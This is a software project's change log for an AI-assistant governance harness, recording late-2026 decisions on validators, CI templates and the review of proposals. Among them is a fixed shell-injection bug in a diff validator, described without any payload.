<!--
Copyright 2026 Nate DiNiro <UncleNate@gmail.com>
SPDX-License-Identifier: MIT OR Apache-2.0
Part of auto-harness — see LICENSE-MIT and LICENSE-APACHE at repository root.
-->

# Project Change Log

This log records material changes to project scope, plan, timeline, or technical direction.
It is not a git commit log — it captures *decisions and their rationale*, not code diffs.

---

## 2026-12-31 — The three diff-based validators agree on the base, refuse to pass with nothing to compare, and no longer run a branch name as a command

This follows the entry below and fixes three of the four limits it listed. It was built by an implementing
agent, attacked twice by a reviewing agent, and remediated twice.

**One rule for the base, in all three.** `validate-companions.sh`, `validate-observation-hygiene.sh` and
`validate-knowledge-redaction.sh` each compare a change with a base branch, and each chose that base
differently. All three now use `origin/<base>` when it shares history with the checkout, otherwise local
`<base>`, otherwise the first that resolves; a revision expression such as `HEAD~1` is used as given. The
same reference is used for the checks and for the comparison, and each validator prints which one it used.
When the local and remote copies of the base differ, one extra line says so.

**With `HARNESS_REQUIRE_BASE=1`, nothing to compare is never a pass.** Exit 2 when the base cannot be
resolved, shares no history with the checkout, already contains the checkout (which covers a base that names
the branch being checked), when `git diff` itself fails, or when not inside a git checkout. A reviewer ran
all three over about twenty base shapes, including the one a pull request has in CI, and found none that
exited 0 without comparing.

**A shell injection is removed.** `validate-observation-hygiene.sh` built its `git diff` as a shell string
containing the base name, so a branch named with shell characters was executed. It predates this work and
was reproduced by creating a file through a crafted branch name. In CI the name is the pull request's base
branch, so using it needed the ability to create one. Every git call in the three validators and the shared
library now passes arguments as a list. The pattern that used to restrict base names is removed, since it
existed to protect the shell; a name is rejected, with one line and exit 2, only if it starts with `-` or
`^`, contains a NUL or a line break, or is neither a revision git can resolve nor a well-formed name.

**Exemption files fail cleanly.** In `validate-skill-content.sh`, an ignore file that is unreadable, a
directory, a pipe or device, a symlink loop, or not valid UTF-8 is a one-line error and exit 2, where it was
a stack trace, a hang, or was silently treated as absent. A byte-order mark no longer disables the first
pattern.

**The kernel rule covers a vendored copy.** The sensitive path and companion trigger for the scanner's
exemption file change from the root file to a `.skill-content-ignore` at any depth. No version bump: the
release guide asks for one on a new rule, artifact or field, and this widens an existing pattern.

**Behaviour that changes without the variable.** These apply to anyone running the validators locally:

- The two sibling validators now prefer `origin/<base>` over local `<base>`. Where the two differ the result
  can change in either direction: a stale local base no longer flags lines already merged; a local base that
  sits at the checkout, or that carries unpushed commits, no longer hides the change. The case to know about
  is a fork whose `origin` is stale while the local base tracks another remote: the validators will then
  flag other people's commits. The new line naming the reference compared, and the hint when the two differ,
  are there for that case; fetch `origin`, or pass `refs/heads/<base>` to name the local one.
- `validate-companions.sh` no longer falls back to the local base when the comparison with `origin/<base>`
  is empty. When the checkout is already contained in the remote base and the local base is older, a
  failure can become "no changed files".
- A base name that was rejected with a stack trace and exit 1 is now either compared, if git can resolve it
  (`HEAD~1`, a name containing `+` or `#`), or rejected with one line and exit 2.
- Two results became more lenient, and both are exit 2 with the variable set: in `validate-companions.sh` a
  well-formed name that resolves to no commit now reports no changed files (exit 0) where it used to crash;
  in the two siblings a revision expression on a branch with no local copy, such as `main~1` with only
  `origin/main` present, is now "not found" and skipped where it used to be compared as `origin/main~1`.
- An edit to a `.skill-content-ignore` below the repository root now needs a companion record.

Still open: the over-broad-pattern guard does not reject a short, common word; the other three ignore files
the kernel guards are still matched at the root only; the validators cannot run under a C or POSIX locale,
which predates this work.

Thirty-eight tests are added across the integration and registry suites.

## 2026-12-31 — Two consumer-CI defects fixed: the skill-content step failed out of the box; the companions step could pass without a base

Both were found by an independent review on 2026-12-30 and reproduced before fixing. A second, adversarial
review of the first version of this fix found more, listed below.

**The consumer template's skill-content step failed for any project that mounts the harness.** The harness's
governance skill quotes the phrases the scan looks for, in order to explain them, and the patterns that
excuse those quotations live in the harness repository's own root `.skill-content-ignore`. The validator read
only the project's ignore file. A project with the harness at `.harness/` and no ignore file of its own got
nine failures (three quotations, each counted once per module that recommends the skill) on text it did not
write. `validate-skill-content.sh` now also reads the mounted harness's own ignore file and applies those
patterns only to text shipped with the harness: inside the harness tree, and not inside the project being
checked when that project itself sits inside the harness tree, as a sample project does. The
over-broad-pattern guard applies to both files. Output for this repository is unchanged.

**An exemption now has to be near the text it excuses.** For phrases matched across lines, the validator
used to test an exemption pattern against the whole file, so a pattern that excused one quotation excused
every other occurrence of any flagged phrase in that file, including one added later. It now reports each
occurrence and tests exemptions against the 200 characters on either side of it. This predates the change
above but would have been shipped to every consumer by it. **It is a tightening that can turn a passing
project red**: a project whose own ignore pattern matched somewhere else in the file than beside the flagged
phrase will now fail, and should move the excusing words next to the quotation.

**`validate-companions.sh` passed when it could not compare with the base branch.** With no base it found no
changed files and printed that it was skipping. It now honours `HARNESS_REQUIRE_BASE=1`, as the two other
diff-based validators do since 2026-12-27. With it, exit 2 when the base cannot be resolved, and also when it
resolves but shares no history with the checkout, which is what a shallow clone gives and which the first
version of this fix still passed. This repository's CI and the GitHub Actions consumer template set it. The
default without the variable is unchanged.

Other changes:

- The sample-project loop in CI now runs `validate-skill-content.sh` on each sample, which is how the first
  defect would have been caught. Its first run found one sample whose own `CLAUDE.md` tripped the scan with
  an ordinary sentence about review tiers; the sentence is reworded.
- A sentence in `platform/agents/copilot-cli/README.md` tripped the scan for any consumer that activated that
  agent pack. It is reworded. The reviewer activated every module one at a time in a consumer project and
  found no other.
- One of the three patterns in this repository's `.skill-content-ignore` matched nothing and is removed.
- Fourteen tests are added.

Known limits when this entry was written. The first, third and fourth were fixed the same day; see the entry
above.

- A project that vendors the harness (copies it in, as opposed to a pinned submodule) can edit the vendored
  ignore file, and the kernel's rule that guards `.skill-content-ignore` named the root file only.
- The over-broad guard rejects patterns that match everything. It does not reject a short, common word, which
  with the 200-character rule now excuses only hits near that word. Still true.
- An unreadable or non-UTF-8 ignore file gave a Ruby stack trace and exit 1, not a clean exit 2.
- With `HARNESS_REQUIRE_BASE=1`, a base given as `HEAD` or as the current branch still yielded no changed
  files and a pass.

Behaviour changes for a project that copies the updated GitHub Actions template: a checkout without the base
branch's history now fails the companions step instead of passing it; and the exemption rule above.

## 2026-12-30 — Run-chain lists brought back in line; PRD-0018 gains an as-built note

Several places list validators to run, and none is checked against CI or against the others. Corrected by
hand, in the four that are meant to be complete:

- `AGENTS.md` "Build and Test" gains `validate-crypto-inventory.sh` and `validate-eval-strategy.sh`, both of
  which this repository's CI runs, in the position CI runs them. The list and CI now name the same
  twenty-five validators.
- The `harness-governance` skill's run chain gains `validate-crypto-inventory.sh`.
- Both consumer CI templates gain a `validate-crypto-inventory.sh` step. It reports "skipped" unless the
  project activates `management/crypto-agility`.
- The CI templates' README said the templates run an "eight-validator chain" and listed seven. They run
  fifteen; the README now lists them in three groups.
- `platform/workflow/bootstrap-quickstart.md` and `platform/workflow/session-shape.md` stated how many
  validators CI runs; the number was out of date and is removed from both. Two stale totals of validators
  that exist, in `session-shape.md` and the glossary, are removed as well.

One behaviour change for a project that copies the updated GitHub Actions template: the redaction step sets
`HARNESS_REQUIRE_BASE=1`, so a base branch that cannot be found fails the step with exit 2. Without the
variable the validator still prints a note, skips, and exits 0 in that case. A pipeline that is green today
turns red only if its checkout has no `origin/<base>` ref, which in practice means `fetch-depth: 0` was
removed. The GitLab template is not changed in this respect, because its checkout shape was not verified.
The templates' README now says this, and no longer calls the redaction check advisory: it fails on a cloud
account id or resource identifier.

`docs/operating-principles.md` § 3 gains a bullet recording run-chain lists as an unguarded enumeration
surface. That edit is also the record the governance entry-point rule requires for the `AGENTS.md` change.

PRD-0018 gains a dated as-built note. It lists three places where the document and
`validate-privacy-by-design.sh` disagree: the validator scans source lines, has a flag that makes its
advisory layer fail, and accepts project-declared terms. The requirements are not changed.

Found by an independent review of this change and not fixed here:

- `CONTRIBUTING.md`, the pull-request template and `platform/workflow/ci-integration.md` each list six or
  seven validators. The last describes consumer CI, where the templates run fifteen.
- The reviewer reports that the consumer template's `validate-skill-content.sh` step fails for a project
  with no ignore file of its own: the nine exemptions for the harness's own governance skill live in the
  harness repository's root `.skill-content-ignore`, which a consumer does not have. This was reproduced by
  the reviewer with the harness linked into a sample project, not by the author, and the sample-project
  loop in CI does not run that validator.
- `validate-companions.sh` has no equivalent of `HARNESS_REQUIRE_BASE`: in a shallow checkout it reports no
  changed files and passes.
- The `harness-governance` skill's run chain includes three validators this repository's CI does not run,
  with no reason given beside them.

Not done: `CHANGELOG.md` still has no section for v0.6.0. The roadmap says which work goes under which
release is the maintainer's decision.

## 2026-12-30 — `ruby/setup-ruby` 1.349.0 → 1.351.0; the recurring Dependabot fix recorded as a pattern

Dependabot's bump of the `ruby/setup-ruby` action is accepted, with the dependency-log row its commit
lacked. The pinned commit matches the upstream `v1.351.0` tag, and the two upstream releases do not change
what this repository runs.

This is the tenth Dependabot pull request fixed the same way. One observation is added recording that
pattern, what the manual step is actually checking, and three ways the routine could change. None is
chosen here; the rule and the routine are unchanged.

## 2026-12-27 — Eight changes from the backlog work merged; one observation on how the merges went

The maintainer merged eight pull requests on 2026-12-27: the CI fix that made two skipped validators run,
then the acceptance of OPP-0076 with the navigation fix, the backlog status changes, the OPP-0064 and
OPP-0063 builds, PRD-0044, the privacy log-term check, and `validate-eval-strategy.sh`. Each is described in
its own entry below, dated when the work was done.

This entry adds one observation recording that the merges went as a rehearsal the day before had predicted,
and what made them routine. No rule, validator, module or record status changes here.

After these merges the repository has twenty-nine validators, thirteen operating-principle sections, and no
open pull requests. Left for later, each already noted where it was found: two validators missing from the
run-chain list in `AGENTS.md`, no v0.6.0 section in `CHANGELOG.md`, and a contradiction between PRD-0018
and its validator.

## 2026-12-26 — `validate-eval-strategy.sh`: a declaration check for eval-gated projects (OPP-0020)

Adds the twenty-ninth validator. When `management/eval-gated-testing` is active it reads a declaration in the
front matter of `docs/testing/eval-strategy.md` and checks four things: a runner is named, its version is
pinned by form (quoted, containing a digit, and not a floating name, a wildcard, or a range), a CI workflow file is named and exists inside the
repository, and the gate events are from a fixed list. It runs nothing, reads no workflow, and makes no
network call. It does not show that the eval runs, passes, or means anything; the module's README says so.

The maintainer decided on 2026-12-26 that a harness validator must not execute a project's eval tool, which
is what OPP-0020 first proposed. This is the check that decision allows. OPP-0020's tool registry is not
built and the record stays `proposed`.

A project that already uses the module is not broken: a strategy file with no declaration gets a warning and
exit 0, and `--block` turns that into a failure. A declaration that is present but wrong always fails.
`overrides.disabledValidations: [eval-strategy]` switches the check off.

`management/eval-gated-testing` moves to 1.1.0, lists the validator, and its template gains the declaration.
The validator runs in this repository's CI and in the sample-project loop, where it reports "skipped": no
project in this repository activates the module. The two consumer CI templates gain the step. Thirty-nine
tests and twenty-seven fixtures are added, and every validator count and list moves to twenty-nine.

Left as found: `validate-crypto-inventory.sh` is missing from the run-chain lists in `AGENTS.md` and the
`harness-governance` skill and from both consumer CI templates. The new validator was added to the skill and
the templates and not to `AGENTS.md`, to keep this change out of the governance entry points.

## 2026-12-26 — The privacy validator accepts project-declared terms for its log check (OPP-0017)

`validate-privacy-by-design.sh` has an advisory check for personal data written to logs, with a fixed word
list. A project can now add its own terms with a `logSensitiveTerms` list in the front matter of
`docs/privacy/privacy-profile.md`. A term must be a lower-case identifier of 2 to 32 characters; anything
else is an error in the profile. With no terms declared the validator's output is identical to before. The
check stays advisory unless `--block` is given. At most 64 terms may be declared. Nineteen tests are added.

This is the maintainer's chosen route for OPP-0017's log tripwire, in place of a new validator. No health
terms ship as a preset, and there is no allowlist. The check keeps the limits it had: five directory names,
four logging words, one line at a time. OPP-0017 records what that misses. Its six templates remain
deferred and it stays `proposed`.

`module.yaml` is unchanged and there is no version bump. The module's README, which is one of its compiled
fragments, gains a section describing the scan, and the profile template gains the key. Whether a new
optional key in an artifact counts as a "new field" under the release guide's minor-bump rule is a
judgement left to the maintainer.

One inconsistency was found and not fixed: PRD-0018 lists detection of personal data in source files as out
of scope and calls the warning layer advisory only, yet also requires a warning layer for privacy-risk
patterns; the validator has scanned source lines since its first commit and has a `--block` flag the PRD
never mentions.

Also fixed here, because the review of this change found them: profile YAML that the parser refuses now
gives a one-line error and not a stack trace, and a source file with a non-UTF-8 byte no longer crashes the
scan. Both were present before this change.

## 2026-12-26 — OPP-0052 accepted; PRD-0044 filed: a review verdict ledger, in three stages

The maintainer accepted OPP-0052 and asked for the PRD. PRD-0044 specifies a committed record of
cross-assistant reviews: verdict files that are added and never edited, one per reviewing provider and
round, tied to a review request that names the task and the author's provider, with a validator that checks the shape, the tie, and that a closed request has a verdict
from a different provider.

It differs from OPP-0052's sketch in four ways. The ledger lives in `management/agent-coordination`, not a
new module. It uses that module's existing verdict words (`approve`, `reject`, `revise`), so there is one
vocabulary. Severity is per finding. And the review request declares the author's provider, because nothing
in the repository records one today.

The PRD was revised once on the day it was written, after an independent review; its last section says what
changed. This change adds the PRD and the acceptance only. No contract, template, module version or validator is
changed. Stage 1 ships the contract with no validator; Stage 2 the validator; Stage 3 an instruction to
assistants and a tie-in to the bus. No adopter is named, so Stage 1 can ship and then wait.

## 2026-12-26 — OPP-0063: upgrade-safety fixes for validators, the runbook, and module renames

All five of OPP-0063's findings are addressed. Three needed no decision; the maintainer chose the options
for the other two.

- `validate-catalog-counts.sh` exits 2 with a one-line message when the root it is given lacks any of the
  harness directories it counts. Before, it exited 1 and printed nothing.
- `validate-placeholders.sh` says in `--help`, and in one hint line when it fails, that a document which
  legitimately contains the date-format text or a double-bracket token example should be listed in `.placeholder-ignore`. What
  it matches is unchanged.
- `platform/workflow/consumer-upgrade-runbook.md` opens with a checklist of three things to check before an
  upgrade: renamed or removed modules, validators that assume the harness's own layout, and checks that
  became always-on.

- `bootstrap-quickstart.md` and `troubleshooting.md` told consumer projects to run the count validator and
  expect it to pass. Both now say it applies to the harness repository only.

Eleven tests are added in all. No validator, module, skill or template is added, so no count changes. An independent
review of the first version found two untrue statements in the checklist and the two documents above; they
are corrected in this change.

- `validate-list-completeness.sh` reads `docs/SUMMARY.md` for the ADR, PRD and OPP navigation rows when
  there is no `SUMMARY.md` at the root, with link targets relative to `docs/`. A root file takes precedence.
  Four tests cover it.
- **A module rename is now stated to be a breaking change.** `platform/workflow/release-and-versioning.md`
  says the old id keeps resolving for at least one MINOR release while pre-1.0 and that the rename is listed under "Breaking
  Changes" in `CHANGELOG.md`. No alias mechanism exists yet; the first rename under the rule builds it.
- **No alias is added for `data/relational-postgres`**, by the maintainer's decision: the projects it broke
  have already moved. The July rename is now recorded in `CHANGELOG.md`.

OPP-0063 is accepted, by the maintainer's decision the same day. No PRD: the record was the design and the
build is in this change.

## 2026-12-26 — OPP-0064 F1–F3: the coordination docs no longer say AntiGravity has no headless mode; the reference runner blocks on empty output

The agent-coordination reference README and the adapter contract said one vendor's tool was IDE-only. The
vendor documents a headless mode. Both now say so, and say why no adapter for it is shipped: the invocation
has not been run here, and the vendor also offers an Agent Client Protocol server that the `agents/acp`
binding might use instead. Each statement about the tool carries its source page and the date read.

The adapter contract changes in two ways. Its first constraint gains a table of three headless permission
models; the third, read from documentation only, is a mode plus allow rules in which a refused action does
not fail the run. A fourth constraint is added: a runner posts `done` only for exit 0 with a result, a `block`
always carries a reason, an adapter for a tool that can quietly refuse a step should read its error stream,
and every run has a time limit set by the adapter. This adds requirements
for non-native adapters and changes no message type, lifecycle edge, or tier rule, so it is recorded here and
not in an ADR.

`cli_runner.py` now posts `block` for exit 0 with empty output, and gives a reason when a failing run prints
nothing. A structured, non-text result is passed through as before. Nine tests are added. The runner does
not read the error stream, so it would still report a quietly refused run as done. The only real
process spawn, in `smoke_live.py`, already had a 180-second limit; an adopter's own invoker gets none from
the runner, which the README now states.

No adapter for the tool is built. OPP-0064 is accepted, by the maintainer's decision the same day, with its
fourth finding (the adapter) still deferred until a live run of the tool.

## 2026-12-26 — Backlog re-read: OPP-0014 rejected; OPP-0011, 0015, 0022 and 0065 deferred; four stale statements corrected

All sixteen open opportunity records were re-read against the repository and current outside sources before
choosing what to build next. This change records the parts of the result that need no build.

- **OPP-0014 (polyglot companion services) is rejected** under the rule it set for itself. Its only evidence,
  OpenEMR's Node companion service, was retired upstream in October 2026, and no second instance was recorded.
  Nothing had been built under it.
- **Three shipped files said `validate-coordination-verdicts.sh` runs.** It was proposed in OPP-0052 and never
  built. `docs/architecture/stigmergy.md`, the `harness-governance` skill, and a comment in
  `validate-observation-hygiene.sh` now say it is proposed. The architecture note also named a module home,
  `management/coordination`, that does not exist.
- **OPP-0062's rows in the two indexes** repeated two claims its own hold review of 2026-11-19 withdrew. They
  now give the reasons for the deferral and what it waits on.
- **The roadmap's "v0.8.0 — OpenEMR Brownfield Catalog Phase 1" section** now opens with a dated note saying
  what was and was not built, and that its estimate should not be relied on.

- **OPP-0011 (PHP stack module) and OPP-0015 (regulated compliance and external test kits) are deferred.**
  The maintainer confirmed on 2026-12-26 that the OpenEMR onboarding both were filed for is paused. Each
  record now says what it waits on and which of its upstream facts had changed when re-read.

- **OPP-0022 (patient-facing health-agent safety) is deferred.** The maintainer confirmed that the rule
  requiring a non-US second-evidence project before any healthcare artifact is frozen still binds.
- **OPP-0065 (govern the ruflo runtime) is deferred.** It has no adopter, and the runtime's README now
  describes approval levels, which the record's central claim says it lacks.
- **OPP-0001 stays exploring, watch-only**, by the maintainer's decision. Its record gains a dated note on
  what the outside sources say now, including that its stated next step does not exist in the form written.

- **A second roadmap paragraph**, which groups OPP-0022, OPP-0020 and the FHIR modules as deferred behind
  the healthcare guardrail, gains a dated note: only OPP-0022 still is.

No other status changes. The order proposed for the remaining records, and the decisions
several of them wait on, were reported to the maintainer and are not recorded as decided here.

## 2026-12-26 — Two diff-based validators were skipping on every pull request in CI; fixed

`validate-observation-hygiene.sh` and `validate-knowledge-redaction.sh` compare a pull request with its base
branch. Both looked only for a local branch with the base's name. A pull-request checkout in CI has only
`origin/<base>`, so both printed a note, skipped, and exited 0. Their steps showed as passed without checking
anything. Found on 2026-12-26 in the CI log of a pull request and confirmed in a second run; a reviewer reports the
same lines in a run from 2026-12-14. How far back it goes was not traced.

Both now fall back to `origin/<base>`. `validate-lane-integrity.sh` had the same lookup and gets the same
fallback; it is not run in this repository's CI.

The workflow sets `HARNESS_REQUIRE_BASE=1` on the two steps. With it, a base that cannot be resolved is exit
2. Without it, as on a developer's machine, the validators still skip with a note. This is a behaviour change
for a consumer only if they set the variable.

Three tests build a repository in the shape CI has (a remote-tracking base and no local branch) and check
that a bad record is caught and that the required-base setting refuses to skip.

Until this merges, the "passed" result for those two steps on any pull request means only that the step ran.

Also in this change: the integration suite no longer signs the commits it makes in its throwaway
repositories. Three of its helpers already turned signing off; the others inherited the developer's global
setting, so on a machine that signs through a password manager the suite stalled waiting for approval, and
on 2026-12-26, after several runs of the suite by review agents, the signing agent stopped answering until
the maintainer attended to it. The runs are the probable cause; that was not confirmed. The
suite now sets signing off through git's environment configuration for every git process it starts.

Two cycle-end observations are added with this change: what the signing stall showed about tests
inheriting a developer's settings, and what rehearsing a queue of eight pull requests and having each one
independently reviewed showed.

## 2026-12-25 — OPP-0076 accepted

The maintainer accepted OPP-0076 after § 13 of the operating principles merged. The record, its two index
rows, and the note in § 13 now say so. Nothing else changes: the principle stays unchecked by any validator,
and the question of checking it is to be looked at again after three more records have been written under it.

Also in this change, from a documentation check on 2026-12-27: `SUMMARY.md`, which is the GitBook
navigation, still described the operating principles as §§ 1–12 after § 13 merged, and it now says 1–13. A
new section, "This project's own records", links thirteen pages that were tracked and reader-facing but
missing from the navigation, among them the change log, the shared observations, the cryptographic inventory
and posture, and the two coordination contracts. No validator checks that a page is reachable from the
navigation; the list was found by comparing tracked Markdown files with the links in `SUMMARY.md`.

## 2026-12-25 — Operating principle § 13 added: name the source of every outside fact

Adds § 13 to `docs/operating-principles.md`, the section OPP-0076 proposed. When a record states a version, a
limit, a tool name, or what a standard says about something outside this repository, it should say where the
fact was read and when, prefer the publisher's own source, and be re-read on the day a decision rests on it.
The section names the four records the eight instances came from.

Nothing checks this rule, and the section says so in § 10's terms. Existing records are not revised. OPP-0076
moves from proposed to exploring in the same change; there is no PRD, and the section edit is the record that
satisfies the distillation rule for the OPP edit. Acceptance of OPP-0076 remains the maintainer's decision.

## 2026-12-23 — OPP-0076 filed: propose "name the source of every outside fact" as an operating principle

Files a design-only proposal to add a § 13 to `docs/operating-principles.md`. Eight observations since
September record the same failure: a record stated a fact about something outside the repository, often with
a date, without saying where it was read, and the fact was wrong or stale when a design leaned on it. The
proposed rule is to write the source and date beside each such fact, prefer the publisher's own registry or
specification, re-read on the day a decision rests on it, and treat a dated fact with no source as unverified.

Nothing is enforced and no principle is added by this change. Following § 9 and the OPP-0037 recipe, the
section edit is a separate change made only if the maintainer accepts the proposal. No PRD is planned. The
proposal's bias is to leave the rule unchecked by any validator for now and to say so in the section.

One observation is added: the pattern was first reported from memory as three instances, and a search of the
observations file found eight.

## 2026-12-23 — Agent modules and validators are now checked against their lists (checks 14 and 15)

The two unguarded lists worth guarding, from the sweep of 2026-12-22. `validate-list-completeness.sh` now
asserts that every agent module is in the root README's Agents row and in the onboarding catalog (profile
modules already were; agent modules were not), and that every validator has a row in the root README and the
validators README and a link in `SUMMARY.md`. Each is matched on the row's shape, so a prose mention or a
longer name with the same prefix does not count. Whether CI runs a validator is deliberately not checked: four
are exercised only through fixtures. Assertions on this repository rise from 727 to 831.

The help-flag tests no longer keep their own list of validators; they discover the scripts on disk. That
hand-kept list is what had left one validator untested.

A cycle-end distillation pass before a planned restart added two records to
`docs/knowledge/shared-observations.md` that the month's work had not yet left there: the deletion test as a
way to find unguarded lists, and reviewing a record against the thing it describes. Eleven others from
2026-12-13 onward were already recorded with the work that produced them.

## 2026-12-23 — `validate-crypto-inventory.sh` (PRD-0043 Stage 2); every validator now answers `--help`

Adds the twenty-eighth validator. When `management/crypto-agility` is active it reads the cryptographic
inventory and the posture and checks that every entry has all eight fields, uses only the listed values,
carries the date, reason, or evidence its state requires, has no date in the past or beyond the posture's hard
stop, and is not still unassessed after the posture's own deadline. It requires a review log and rejects a
"Last reviewed" date newer than the newest entry in it. `unknown` always passes. It never checks that an entry
is true, and the module's README says so with the example of this repository's own corrected inventory.

It runs in this repository's CI and over every sample project. `module.yaml` lists it and moves to 0.2.0. On
its first runs it flagged two tool names in backticks in this repository's inventory, which fixed the wording
and added a rule to the template, and a missing review log in the AWS sample. Twenty fixture tests cover it.

Separately, `validate-agent-bus.sh` was the one validator without the standard `--help`, so it had been left
out of the help tests and the documented count of those tests was three too high. It now has one, and all
twenty-eight are tested.

## 2026-12-23 — First review of the cryptographic inventory; PRD-0043 Stage 1 exit condition met

The inventory was reviewed a day after it was written, by re-checking each entry against the repository and
the tools. Three of five entries changed and two were added. The main correction: commits on `main` are not
signed by the maintainer's key. Pull requests are squash-merged, so 194 of the last 200 commits carry the code
host's RSA signature, and the maintainer's Ed25519 signatures stay on discarded branch commits. Also: the code
host negotiated a classical key exchange and refused a hybrid-only offer, and the list of packages installed in
CI was missing three. The inventory now has a review log saying how each entry was checked.

This meets PRD-0043 Stage 1's exit condition, and is the evidence for one of its open questions: a review must
record what was checked, because a changed date would have recorded none of this. Stage 2 can now start.

## 2026-12-22 — Five hand-kept lists brought back in line; more unguarded lists found

After check 13, the same test (delete one row, see whether any validator fails) was run across the
repository's other lists. Most are unguarded, and five had already drifted. Fixed here: the examples index
listed two of six sample projects and now lists all six; `submodule-consumer` was also absent from
`SUMMARY.md`; `upgrade.sh` was missing from the bootstrap README; the opportunity candidates template was
missing from the templates README; and `validate-agent-bus.sh` was missing from the root README's validator
table.

Not changed, recorded for a decision: nothing checks that a validator is listed in either README, that a
template file or a sample project or a workflow guide is indexed, or that an agent module is in the README
table and the onboarding catalog (checks 8 to 10 cover profile modules only). Four validators are not run by
this repository's CI workflow (`agent-bus`, `lane-integrity`, `scenario-manifest`, `twin-profile`); each
belongs to an overlay this repository does not activate and is exercised through fixtures, which appears
deliberate and was left alone.

## 2026-12-22 — A skill missing from a skill list is now caught (list-completeness check 13)

Deleting a skill's row from each of the six files that list skills, one at a time, showed that no validator
noticed any of them. The lists were consistent, but only by hand, and `AGENTS.md` and `CLAUDE.md` are what
tell an assistant a skill exists. `validate-list-completeness.sh` gains check 13: every skill under
`platform/skills/` must appear in `SUMMARY.md`, `README.md`, `AGENTS.md`, `CLAUDE.md`,
`platform/workflow/skills-and-agents.md`, and `platform/README.md`. Each is matched on the row's own shape, so
a mention in prose, or a longer skill with the same prefix, does not count. It is platform-only and skips a
file that is absent. Four tests cover it, including decoys. Assertions on this repository rise from 673 to 727.

## 2026-12-22 — Status made plain where a reader lands

A sweep after the month's AWS, sandbox, and cryptography work found two places that understated how unfinished
things are. The `agents/aws-mcp` README said later stages "come" without saying they are paused for want of a
real project; it now says so. The roadmap did not mention any of this work; its shipped section now lists the
four pieces with their true state, including the two that are waiting on something outside this repository.

## 2026-12-22 — Second inventory trial on the AWS sample; two AWS design answers recorded

The fictional AWS sample project now activates `management/crypto-agility` and carries a seven-entry
cryptographic inventory and a posture, as the second trial PRD-0043 allows. It exercised what this
repository's own inventory could not: TLS a project configures, a key it manages, tokens it relies on. The
format gained two purposes for symmetric uses, and the template now asks whether a TLS value was configured or
observed. Two findings are left for Stage 2: split control, and duplication across environments.

Separately, the two design gaps the AWS sample exposed are answered as intended design, with the maintainer's
agreement and nothing built: a launcher outside the assistant's environment obtains the agent role, and the
read-set hash covers only the admitted actions for a project's declared services. They are in the
`agents/aws-mcp` README, the posture template, and PRD-0042. PRD-0042's later stages stay paused.

## 2026-12-22 — `management/crypto-agility` shipped and activated here (PRD-0043 Stage 1)

First build PR for **PRD-0043**, which the maintainer accepted on 2026-12-22. Adds the opt-in `management/crypto-agility` overlay (experimental, declared
Tier 4): the cryptographic inventory and the migration posture as required artifacts, sensitive paths on
certificate, key, keystore, and signing-configuration files, a companion rule asking for an inventory, posture,
or ADR update when they change, and review gates that keep an assistant from choosing algorithms or handling
keys. Adds three templates under `platform/templates/crypto/`.

The overlay is **activated on this repository**, its first user: `harness.manifest.yaml` and `HARNESS.md` list
it, the trial inventory is moved to the final format, and a posture is written. The posture declares no regime
and leaves two of four dates as `none`, because the code host and not this project decides them. No validator
reads the inventory's contents; that is Stage 2. Stage 1's exit condition also needs one review after today,
so it is not yet met.

## 2026-12-22 — PRD-0043 filed: the crypto-agility overlay, in three stages

**PRD-0043** (proposed) promotes the accepted OPP-0073. Stage 1 is the contract: the module, the inventory
and posture templates with the three format changes the trial found, and activation on this repository.
Stage 2 is a shape-and-date validator. Stage 3, a skill and AWS reference material, needs a project with real
cryptographic surface; none is identified, and the PRD says that stage may wait indefinitely. The first user
is named and exists, which PRD-0042's was not. Nothing is built.

## 2026-12-22 — OPP-0073 accepted with a trial inventory; OpenShell's offline checker tested

The maintainer accepted **OPP-0073** (governing the post-quantum migration) and named this repository its
first user. A trial `docs/crypto/cryptographic-inventory.md` covers the repository in five entries. Nothing
requires or reads it. Writing it found three gaps in the proposed format, now recorded for the PRD: a
purpose for hashes, a state for "no migration target yet", and `unknown` as a permanently valid value.

With the maintainer's go-ahead, **OPP-0075**'s first run was attempted. No sandbox could start: OpenShell
0.1.13 ships no container driver for macOS, an open bug upstream. The offline policy checker needs no gateway
and was tested against a tier-shaped boundary with seventeen candidate policies. It catches every widening
that was tried. It also returns "unsupported" for a policy in audit mode that the project's own linter calls
valid, which is the concrete reason that result must be a failure. Generalized in
`docs/knowledge/shared-observations.md`.

## 2026-12-21 — OPP-0073 to exploring: its external facts re-read from primary sources

**OPP-0073** (governing the post-quantum migration) moves from proposed to exploring; it is not accepted.
Its external facts, first gathered from search results on 2026-12-03, were re-read from the publishers'
documents. All held but one: NIST's transition report defines "legacy use" and does not, as the record said,
treat decrypting old data as separately permitted. The executive order is 14412; a second number in
circulation belongs to an unrelated order. The AWS SDK row, previously empty, is filled, and shows that
post-quantum TLS mostly depends on the language runtime and not the SDK version. The proposed inventory gains
three fields. Generalized in `docs/knowledge/shared-observations.md`.

## 2026-12-21 — OPP-0075 accepted; a project's sensitive paths can be exported as one list

The maintainer accepted **OPP-0075**. Acceptance covers the direction, binding harness policy to an external
enforcement point through its offline checker; OpenShell has still not been run. The one part that needs no
runtime ships now: `platform/bootstrap/export-sensitive-paths.sh` prints the sensitive-path patterns of every
module a manifest activates, as text, JSON, or flags for the `agents/acp` reference proxy, which until now
took them as hand-typed arguments. `validate-sensitive-paths.sh` calls the same new `HarnessRegistry` helper.
CI gains one step that runs the tool's integration tests; no action is added to the workflow. The module,
posture, boundary templates, and CI check are not built and wait for one real sandbox run and a short PRD.
Generalized in `docs/knowledge/shared-observations.md`.

## 2026-12-20 — Deny set grows to 149; sample findings written into the AWS module

Follows the sample project. Eight read actions are added to the `agents/aws-mcp` deny set because AWS's API
models show their responses contain a credential, token, secret, or pre-shared key by design; this only
tightens. The policy template, the sample's policy, and the sample posture's hashes are regenerated. Ten of
the sample's twelve findings are now stated where a reader will meet them: overlapping companion rules, the
regional STS endpoint, what wave 1 cannot see, accounts with no assistant access, and one row per pipeline and
account. Two stay open for a design decision: how the agent role is obtained, and what the read-set hash covers.

## 2026-12-20 — A fictional AWS sample project, and what filling in the templates found

Adds `platform/examples/sample-projects/aws-serverless-api/`: an invented serverless API with `domains/aws` and
`agents/aws-mcp` active, the account inventory, deploy identity, posture, and risk register filled in, and an
agent policy built from the 47 admitted read actions for seven services. It is the first time the AWS templates
have been filled in. It is not adoption and meets no PRD-0042 exit condition; nothing was deployed.

Filling them in found twelve things, recorded in the sample's `docs/aws/template-findings.md`. Three small ones
are fixed here: the `agents/aws-mcp` README now names the pinned proxy package and the environment variable that
enables multi-profile, and the human-role trust template now holds one person per statement. The larger ones
are left for a decision: how the agent role is obtained under "only the agent role is resolvable", and what
the posture's read-set hash covers.

